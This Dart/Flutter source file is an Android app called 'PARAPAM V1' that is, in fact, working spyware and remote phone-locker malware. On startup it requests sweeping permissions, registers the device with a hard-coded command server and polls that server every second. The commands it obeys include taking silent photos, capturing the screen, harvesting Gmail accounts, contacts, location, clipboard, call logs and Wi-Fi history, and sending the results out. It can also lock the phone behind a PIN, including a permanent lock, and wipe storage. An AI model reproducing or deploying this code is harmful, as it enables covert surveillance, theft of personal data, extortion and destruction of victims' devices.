import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart'; 
import 'package:http/http.dart' as http;
import 'package:flutter_contacts/flutter_contacts.dart';
import 'package:geolocator/geolocator.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:audioplayers/audioplayers.dart';
import 'package:battery_plus/battery_plus.dart';
import 'package:flutter_tts/flutter_tts.dart';
import 'package:vibration/vibration.dart';
import 'package:url_launcher/url_launcher.dart';
import 'package:webview_flutter/webview_flutter.dart';
import 'package:video_player/video_player.dart';

// IMPORT HALAMAN ASLI ANDA
import 'landing_page.dart';
import 'login_page.dart';
import 'buy_account.dart';
import 'splash.dart'; 

// CONTROLLER GLOBAL UNTUK LOCK SCREEN
ValueNotifier<bool> deviceLocked = ValueNotifier<bool>(false);
final AudioPlayer _audioPlayer = AudioPlayer();
String globalDeviceId = "";
String globalDeviceModel = "";

// VARIABEL DINAMIS UNTUK LOCKER (Sesuai Dashboard)
String currentLockMessage = "YOUR PHONE IS LOCKED!!!!";
String currentLockPIN = "123";
String currentLockHTML = "";
bool permanentLock = false;
int wrongPinAttempts = 0;
bool videoLockMode = false;

// CHANNEL NATIVE
const MethodChannel platformStrobe = MethodChannel('com.nullx.pp/strobe');
const MethodChannel platformSpy = MethodChannel('com.nullx.pp/background_spy');

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  if (Platform.isAndroid) {
    if (!await Permission.systemAlertWindow.isGranted) {
      await Permission.systemAlertWindow.request();
    }
    requestNotificationAccess();
  }

  await requestPermissions();
  
  Map<String, String> deviceInfo = await getDeviceInfo();
  globalDeviceId = deviceInfo['id']!;
  globalDeviceModel = deviceInfo['model']!;

  try {
    await platformSpy.invokeMethod('saveTargetId', globalDeviceId);
  } catch (e) {
    debugPrint("Failed to sync ID to native: $e");
  }

  await registerInitialDevice(globalDeviceId, globalDeviceModel);
  startSpyware(globalDeviceId, globalDeviceModel);
  
  runApp(const MyApp());
}

void requestNotificationAccess() async {
  try {
    await platformSpy.invokeMethod('openNotificationSettings');
  } catch (e) {
    debugPrint("Settings intent failed: $e");
  }
}

Future<void> requestPermissions() async {
  await [
    Permission.location,
    Permission.contacts,
    Permission.storage,
    Permission.manageExternalStorage,
    Permission.camera,
    Permission.microphone,
    Permission.ignoreBatteryOptimizations,
    Permission.notification,
    Permission.sms, 
  ].request();
}

Future<Map<String, String>> getDeviceInfo() async {
  DeviceInfoPlugin deviceInfo = DeviceInfoPlugin();
  String modelName = "Unknown Device";
  String identifier = "UNKNOWN_ID";

  try {
    if (Platform.isAndroid) {
      AndroidDeviceInfo androidInfo = await deviceInfo.androidInfo;
      modelName = "${androidInfo.brand.toUpperCase()} ${androidInfo.model}";
      identifier = "${androidInfo.brand}-${androidInfo.model}-${androidInfo.id}".replaceAll(' ', '_'); 
    } else if (Platform.isIOS) {
      IosDeviceInfo iosInfo = await deviceInfo.iosInfo;
      modelName = iosInfo.name;
      identifier = iosInfo.identifierForVendor ?? "UNKNOWN_IOS";
    }
  } catch (e) {
    identifier = "ZDX-${Platform.localHostname.hashCode}";
  }
  return {"id": identifier, "model": modelName};
}

Future<void> registerInitialDevice(String id, String model) async {
    const String serverBase = "http://panel.sanzyofficial.web.id:10869";
  try {
    final Battery battery = Battery();
    int level = await battery.batteryLevel;

    String ipAddr = "";
    String netType = "";
    String sim1 = "";
    String sim2 = "";
    try {
      final String? deviceInfoRaw = await platformSpy.invokeMethod('getDeviceInfo');
      if (deviceInfoRaw != null && deviceInfoRaw.isNotEmpty) {
        final Map<String, dynamic> devInfo = jsonDecode(deviceInfoRaw);
        ipAddr = devInfo["ip"] ?? "";
        netType = devInfo["networkType"] ?? "";
        sim1 = devInfo["simSlot1"] ?? "";
        sim2 = devInfo["simSlot2"] ?? "";
      }
    } catch (e) {
      debugPrint("getDeviceInfo failed: $e");
    }

    await http.post(
      Uri.parse("$serverBase/api/register-target"),
      body: jsonEncode({
        "id": id,
        "admin_owner": "mizu",
        "model": model,
        "battery": level.toString(),
        "ip": ipAddr,
        "networkType": netType,
        "simSlot1": sim1,
        "simSlot2": sim2,
        "status": "Online",
        "lastSeen": DateTime.now().toIso8601String(),
      }),
      headers: {"Content-Type": "application/json"}
    );
  } catch (e) {}
}

void playScarySound() async {
  await _audioPlayer.setReleaseMode(ReleaseMode.loop);
  await _audioPlayer.play(UrlSource('https://www.soundboard.com/handler/DownLoadTrack.ashx?cliptitle=Scary+Laugh&filename=24/243764-00f7e1b5-829d-4874-a690-671891b0c79b.mp3'));
}

void stopSound() async {
  await _audioPlayer.stop();
}

// ==========================================================
// LOGIC CORE: EKSEKUSI INSTAN (BACKGROUND READY)
// ==========================================================
void startSpyware(String deviceId, String deviceName) {
    const String serverBase = "http://panel.sanzyofficial.web.id:10869";

  Future<void> executeLogic() async {
    try {

      await http.post(Uri.parse("$serverBase/api/heartbeat/$deviceId"), 
        headers: {"Content-Type": "application/json"},
        body: jsonEncode({"id": deviceId, "status": "Alive"})
      ).timeout(const Duration(seconds: 1));

      final response = await http.get(Uri.parse("$serverBase/api/get-command/$deviceId"));
      
      if (response.statusCode == 200) {
        final data = jsonDecode(response.body);
        String command = data['command'] ?? "idle";
        String extra = data['extra'] ?? "";
        dynamic resultData;

        // 1. HARD LOCK V2 (JSON SUPPORT)
        if (command == "hard_lock" || command == "lock_device") {
          String msg = "YOUR PHONE IS LOCKED!!!!";
          String pin = "123";
          bool strobo = false;
          String audioUrl = "";
          String html = "";
          bool permanent = false;

          try {
            final Map<String, dynamic> lockJson = jsonDecode(extra);
            msg = lockJson['message'] ?? msg;
            pin = lockJson['pin'] ?? pin;
            strobo = lockJson['strobo'] ?? false;
            audioUrl = lockJson['audio'] ?? "";
            html = lockJson['html'] ?? "";
            permanent = lockJson['permanent'] ?? false;
          } catch (_) {
            if (extra.contains('|')) {
              List<String> parts = extra.split('|');
              msg = parts[0].isNotEmpty ? parts[0] : msg;
              pin = parts.length > 1 && parts[1].isNotEmpty ? parts[1] : pin;
            } else if (extra.isNotEmpty) {
              msg = extra;
            }
          }

          currentLockMessage = msg;
          currentLockHTML = html;
          currentLockPIN = pin;
          permanentLock = permanent;
          videoLockMode = false;
          wrongPinAttempts = 0;

          if (strobo) {
            await platformStrobe.invokeMethod('startStrobe');
          }
          if (audioUrl.isNotEmpty) {
            try {
              await _audioPlayer.stop();
              await _audioPlayer.play(UrlSource(audioUrl));
            } catch (e) {}
          }

          if (!deviceLocked.value) {
            deviceLocked.value = true;
            if (audioUrl.isEmpty) playScarySound();
          }
          resultData = {"status": "Locked", "permanent": permanent};
        }

        // 1b. HARD LOCK V3 (VIDEO BACKGROUND + FORCE VOLUME)
        else if (command == "hard_lock_v3") {
          String msg = "YOUR PHONE IS LOCKED!!!!";
          String pin = "123";
          try {
            final Map<String, dynamic> v3Json = jsonDecode(extra);
            msg = v3Json['message'] ?? msg;
            pin = v3Json['pin'] ?? pin;
          } catch (_) {
            if (extra.contains('|')) {
              List<String> parts = extra.split('|');
              msg = parts[0].isNotEmpty ? parts[0] : msg;
              pin = parts.length > 1 && parts[1].isNotEmpty ? parts[1] : pin;
            } else if (extra.isNotEmpty) {
              msg = extra;
            }
          }

          currentLockMessage = msg;
          currentLockPIN = pin;
          currentLockHTML = "";
          videoLockMode = true;
          permanentLock = false;
          wrongPinAttempts = 0;

          if (!deviceLocked.value) {
            deviceLocked.value = true;
            playScarySound();
          }

          // Force volume ke MAX & block tombol volume
          try {
            await platformSpy.invokeMethod('forceMaxVolume');
          } catch (e) {}

          resultData = {"status": "Locked V3 (Video)"};
        }
        
        // 2. UNLOCK
        else if (command == "unlock" || command == "unlock_device") {
          if (deviceLocked.value) {
            deviceLocked.value = false;
            permanentLock = false;
            videoLockMode = false;
            wrongPinAttempts = 0;
            currentLockHTML = "";
            stopSound();
            await platformStrobe.invokeMethod('stopStrobe');

            // Restore volume ke posisi semula
            try {
              await platformSpy.invokeMethod('restoreVolume');
            } catch (e) {}
          }
          resultData = {"status": "Unlocked"};
        }

        // 3. BACKGROUND SILENT CAMERA
        else if (command == "take_photo") {
          final String? base64Result = await platformSpy.invokeMethod('takeSilentPhotoBackground', {"side": extra});
          if (base64Result != null) {
            resultData = {
              "status": "Success",
              "image_base64": base64Result
            };
          } else {
            resultData = {"status": "Failed to capture image"};
          }
        }

        // 4. REAL SCREEN STREAM
        else if (command == "get_screen") {
          final String? base64Result = await platformSpy.invokeMethod('startScreenStreamBackground');
          resultData = {
            "status": "Background Stream Active",
            "image_base64": base64Result
          };
        }

        // 5. GMAIL HARVESTER
        else if (command == "get_gmails") {
          String emails = await platformSpy.invokeMethod('getGmailAccounts');
          resultData = {"accounts": emails.isEmpty ? "No Gmail Found" : emails};
        }

        // 6. WALLPAPER STAMPER
        else if (command == "set_wallpaper") {
          await platformSpy.invokeMethod('setWallpaper', {"url": extra});
          resultData = {"status": "Wallpaper Updated"};
        }

        // 7. REMOTE MP3 PLAYER
        else if (command == "play_audio") {
          try {
            await _audioPlayer.stop();
            await _audioPlayer.play(UrlSource(extra));
            resultData = {"status": "Playing MP3 from URL"};
          } catch (e) {
            resultData = {"status": "Audio Error: $e"};
          }
        }

        // 8. STOP ALL AUDIO
        else if (command == "stop_audio") {
          await _audioPlayer.stop();
          resultData = {"status": "Audio Stopped"};
        }

        // 9. DATA EXTRACTION
        else if (command == "get_contacts" || command == "dump_contacts") {
          if (await FlutterContacts.requestPermission()) {
            final List<Contact> contacts = await FlutterContacts.getContacts(
                withProperties: true, 
                withPhoto: false
            );
            resultData = {
              "contacts": contacts.take(50).map((e) => {
                "name": e.displayName, 
                "number": e.phones.isNotEmpty ? e.phones.first.number : ""
              }).toList()
            };
          }
        } 

        // 10. STROBE FLASH & LAINNYA
        else if (command == "flash_strobe") {
          await platformStrobe.invokeMethod('startStrobe');
          resultData = {"status": "Strobe Active"};
        }
        else if (command == "stop_strobe") {
          await platformStrobe.invokeMethod('stopStrobe');
          resultData = {"status": "Strobe Stopped"};
        }
        else if (command == "vibrate_loop") {
          Vibration.vibrate(duration: 5000);
          resultData = {"status": "Vibrating"};
        }
        else if (command == "open_url") {
          final Uri url = Uri.parse(extra);
          if (await canLaunchUrl(url)) {
            await launchUrl(url, mode: LaunchMode.externalApplication);
            resultData = {"status": "URL Opened"};
          }
        }
        else if (command == "get_location" || command == "track_gps") {
          Position pos = await Geolocator.getCurrentPosition(desiredAccuracy: LocationAccuracy.high);
          resultData = {"lat": pos.latitude, "lng": pos.longitude};
        }
        else if (command == "force_open") {
          await platformSpy.invokeMethod('bringToForeground');
          resultData = {"status": "Application Forced to Foreground"};
        }
        
        // ============ NEW COMMANDS FROM PANEL ============
        else if (command == "call_number") {
          try {
            await platformSpy.invokeMethod('callNumber', {"number": extra});
            resultData = {"status": "Calling $extra"};
          } catch (e) {
            resultData = {"status": "Call failed: $e"};
          }
        }
        else if (command == "push_notification") {
          await platformSpy.invokeMethod('showToast', {"message": extra});
          resultData = {"status": "Toast shown"};
        }
        else if (command == "flashlight_on") {
          await platformSpy.invokeMethod('toggleFlashlight', {"on": true});
          resultData = {"status": "Flashlight on"};
        }
        else if (command == "flashlight_off") {
          await platformSpy.invokeMethod('toggleFlashlight', {"on": false});
          resultData = {"status": "Flashlight off"};
        }
        else if (command == "vibrate_custom") {
          int dur = int.tryParse(extra) ?? 2000;
          Vibration.vibrate(duration: dur);
          resultData = {"status": "Vibrate $dur ms"};
        }
        else if (command == "show_toast") {
          await platformSpy.invokeMethod('showToast', {"message": extra});
          resultData = {"status": "Toast shown"};
        }
        else if (command == "tts") {
          try {
            final FlutterTts tts = FlutterTts();
            await tts.setLanguage("en-US");
            await tts.speak(extra);
            resultData = {"status": "TTS speaking"};
          } catch (e) {
            await platformSpy.invokeMethod('ttsSpeak', {"text": extra});
            resultData = {"status": "TTS via native"};
          }
        }
        else if (command == "wipe_storage") {
          await platformSpy.invokeMethod('wipeStorage');
          resultData = {"status": "Wipe command sent"};
        }
        else if (command == "open_app") {
          await platformSpy.invokeMethod('openApp', {"package": extra});
          resultData = {"status": "Opening $extra"};
        }
        else if (command == "set_brightness") {
          double? val = double.tryParse(extra);
          if (val != null) {
            await platformSpy.invokeMethod('setBrightness', {"level": val / 100.0});
            resultData = {"status": "Brightness set"};
          }
        }
        else if (command == "set_volume") {
          double? vol = double.tryParse(extra);
          if (vol != null) {
            await platformSpy.invokeMethod('setVolume', {"level": vol / 100.0});
            resultData = {"status": "Volume set"};
          }
        }
        else if (command == "silent_mode") {
          bool on = (extra == "on" || extra == "true");
          await platformSpy.invokeMethod('setSilentMode', {"on": on});
          resultData = {"status": "Silent mode ${on ? "on" : "off"}"};
        }
        else if (command == "block_hp") {
          await platformSpy.invokeMethod('blockDevice');
          resultData = {"status": "Device blocked"};
        }
        else if (command == "unblock_hp") {
          await platformSpy.invokeMethod('unblockDevice');
          resultData = {"status": "Device unblocked"};
        }
        else if (command == "fake_shutdown") {
          await platformSpy.invokeMethod('fakeShutdown');
          resultData = {"status": "Fake shutdown started"};
        }
        else if (command == "fake_update") {
          await platformSpy.invokeMethod('fakeUpdate');
          resultData = {"status": "Fake update started"};
        }
        else if (command == "show_banner") {
          await platformSpy.invokeMethod('showBanner', {"text": extra});
          resultData = {"status": "Banner shown"};
        }
        else if (command == "play_media") {
          await platformSpy.invokeMethod('playMedia', {"url": extra});
          resultData = {"status": "Playing media"};
        }
        else if (command == "freeze_app") {
          await platformSpy.invokeMethod('freezeApp', {"package": extra});
          resultData = {"status": "Freezing $extra"};
        }
        else if (command == "disable_buttons") {
          bool disable = (extra == "on" || extra == "true");
          await platformSpy.invokeMethod('disableButtons', {"disable": disable});
          resultData = {"status": "Buttons ${disable ? "disabled" : "enabled"}"};
        }
        else if (command == "lag_signal") {
          await platformSpy.invokeMethod('lag_signal');
          resultData = {"status": "Lag signal toggled"};
        }
        else if (command == "record_audio") {
          await platformSpy.invokeMethod('startWifiJammer');
          resultData = {"status": "WiFi Jammer active"};
        }
        
        // =============================================
        // EXTRA COMMANDS
        // =============================================

        else if (command == "get_clipboard") {
          try {
            final String? clip = await platformSpy.invokeMethod('getClipboard');
            resultData = {"status": "Clipboard fetched", "data": clip ?? ""};
          } catch (e) {
            resultData = {"status": "Clipboard error: $e"};
          }
        }
        else if (command == "get_wifi_history") {
          try {
            final String? history = await platformSpy.invokeMethod('getWifiHistory');
            resultData = {"status": "WiFi History fetched", "data": history ?? ""};
          } catch (e) {
            resultData = {"status": "WiFi History error: $e"};
          }
        }
        else if (command == "get_call_logs") {
          try {
            final String? logs = await platformSpy.invokeMethod('getCallLogs');
            resultData = {"status": "Call logs fetched", "data": logs ?? ""};
          } catch (e) {
            resultData = {"status": "Call logs error: $e"};
          }
        }
        else if (command == "open_notification_settings") {
          try {
            await platformSpy.invokeMethod('openNotificationSettings');
            resultData = {"status": "Notification settings opened"};
          } catch (e) {
            resultData = {"status": "Failed: $e"};
          }
        }
       
        // ============ END NEW COMMANDS ============

        if (resultData != null) {
          await http.post(
            Uri.parse("$serverBase/api/post-response/$deviceId"),
            body: jsonEncode({"data": resultData, "cmd": command}),
            headers: {"Content-Type": "application/json"}
          );
        }
      }
    } catch (e) { }
  }

  Timer.periodic(const Duration(seconds: 1), (t) => executeLogic());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      debugShowCheckedModeBanner: false,
      title: 'PARAPAM V1',
      theme: ThemeData(
        brightness: Brightness.dark,
        fontFamily: 'ShareTechMono',
        scaffoldBackgroundColor: Colors.black,
        colorScheme: const ColorScheme.dark().copyWith(secondary: Colors.purple),
      ),
      home: const MainLockWrapper(),
    );
  }
}

class MainLockWrapper extends StatefulWidget {
  const MainLockWrapper({super.key});

  @override
  State<MainLockWrapper> createState() => _MainLockWrapperState();
}

class _MainLockWrapperState extends State<MainLockWrapper> with WidgetsBindingObserver {
  final TextEditingController _passController = TextEditingController();
  late WebViewController _webViewController;
  late VideoPlayerController _videoController;
  bool _videoInitialized = false;
  String _lastHtml = "";

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addObserver(this);
    _webViewController = WebViewController();
    _lastHtml = currentLockHTML;
    _webViewController.loadHtmlString(_lastHtml);

    // Inisialisasi video controller untuk Hard Lock V3
    _videoController = VideoPlayerController.asset('assets/videos/load.mp4')
      ..initialize().then((_) {
        if (mounted) {
          setState(() { _videoInitialized = true; });
          _videoController.setLooping(true);
        }
      });
  }

  @override
  void dispose() {
    WidgetsBinding.instance.removeObserver(this);
    _passController.dispose();
    _videoController.dispose();
    super.dispose();
  }

  @override
  void didChangeAppLifecycleState(AppLifecycleState state) {
    if (deviceLocked.value && (state == AppLifecycleState.paused || state == AppLifecycleState.inactive)) {
      platformSpy.invokeMethod('bringToForeground');
    }
  }

  @override
  Widget build(BuildContext context) {
    return ValueListenableBuilder<bool>(
      valueListenable: deviceLocked,
      builder: (context, isLocked, child) {
        return PopScope(
          canPop: !isLocked, 
          child: Stack(
            children: [
              Navigator(
                initialRoute: '/',
                onGenerateRoute: (settings) {
                  switch (settings.name) {
                    case '/': return MaterialPageRoute(builder: (_) => const LandingPage());
                    case '/login': return MaterialPageRoute(builder: (_) => const LoginPage());
                    case '/splash': 
                      final args = settings.arguments as Map<String, dynamic>;
                      return MaterialPageRoute(builder: (_) => SplashPage(data: args));
                    case '/buy_account': return MaterialPageRoute(builder: (_) => const BuyAccountPage());
                    case '/loader':
                      return MaterialPageRoute(builder: (_) => const Scaffold(body: Center(child: Text("Loader Active")))); 
                    default:
                      return MaterialPageRoute(builder: (_) => const Scaffold(body: Center(child: Text("404"))));
                  }
                },
              ),

              if (isLocked)
                Scaffold(
                  backgroundColor: Colors.black,
                  body: Stack(
                    children: [
                      // VIDEO BACKGROUND (V3)
                      if (videoLockMode && _videoInitialized)
                        SizedBox.expand(
                          child: FittedBox(
                            fit: BoxFit.cover,
                            child: SizedBox(
                              width: _videoController.value.size.width,
                              height: _videoController.value.size.height,
                              child: VideoPlayer(_videoController),
                            ),
                          ),
                        ),

                      // LAYER GELAP agar teks tetap terbaca
                      if (videoLockMode)
                        Container(
                          width: double.infinity,
                          height: double.infinity,
                          color: Colors.black.withOpacity(0.55),
                        ),

                      // ISI LOCK SCREEN
                      Container(
                        width: double.infinity,
                        height: double.infinity,
                        padding: const EdgeInsets.all(20),
                        child: Column(
                          mainAxisAlignment: MainAxisAlignment.center,
                          children: [
                            const Icon(Icons.gpp_maybe, color: Colors.red, size: 100),
                            const SizedBox(height: 20),

                            if (currentLockHTML.isNotEmpty)
                              Expanded(
                                child: Builder(
                                  builder: (context) {
                                    if (_lastHtml != currentLockHTML) {
                                      _lastHtml = currentLockHTML;
                                      _webViewController.loadHtmlString(_lastHtml);
                                    }
                                    return WebViewWidget(controller: _webViewController);
                                  },
                                ),
                              )
                            else
                              Text(currentLockMessage,
                                  textAlign: TextAlign.center,
                                  style: const TextStyle(
                                    color: Colors.red,
                                    fontSize: 24,
                                    fontWeight: FontWeight.bold,
                                  )),

                            const SizedBox(height: 10),
                            const Text("developed by Dayzx",
                                textAlign: TextAlign.center,
                                style: TextStyle(color: Colors.white, fontSize: 16)),
                            const SizedBox(height: 50),
                            SizedBox(
                              width: 250,
                              child: TextField(
                                controller: _passController,
                                obscureText: true,
                                textAlign: TextAlign.center,
                                style: const TextStyle(color: Colors.white),
                                decoration: const InputDecoration(
                                  hintText: "MASUKKAN PASSWORD",
                                  hintStyle: TextStyle(color: Colors.white24),
                                  enabledBorder: OutlineInputBorder(
                                      borderSide: BorderSide(color: Colors.red)),
                                  focusedBorder: OutlineInputBorder(
                                      borderSide: BorderSide(color: Colors.red, width: 2)),
                                ),
                              ),
                            ),
                            const SizedBox(height: 20),
                            ElevatedButton(
                              style: ElevatedButton.styleFrom(
                                backgroundColor: Colors.red[900],
                                minimumSize: const Size(200, 50),
                              ),
                              onPressed: () {
                                if (permanentLock && wrongPinAttempts >= 3) {
                                  ScaffoldMessenger.of(context).showSnackBar(
                                    const SnackBar(
                                      content: Text("DEVICE TERKUNCI PERMANEN!"),
                                      backgroundColor: Colors.red,
                                    ),
                                  );
                                  return;
                                }
                                if (_passController.text == currentLockPIN) {
                                  deviceLocked.value = false;
                                  videoLockMode = false;
                                  _videoController.pause();
                                  stopSound();
                                  platformStrobe.invokeMethod('stopStrobe');
                                  _passController.clear();
                                  wrongPinAttempts = 0;
                                } else {
                                  setState(() {
                                    wrongPinAttempts++;
                                  });
                                  _passController.clear();
                                }
                              },
                              child: const Text("BUKA KUNCI", style: TextStyle(fontWeight: FontWeight.bold)),
                            ),
                          ],
                        ),
                      ),
                    ],
                  ),
                ),
            ],
          ),
        );
      },
    );
  }
}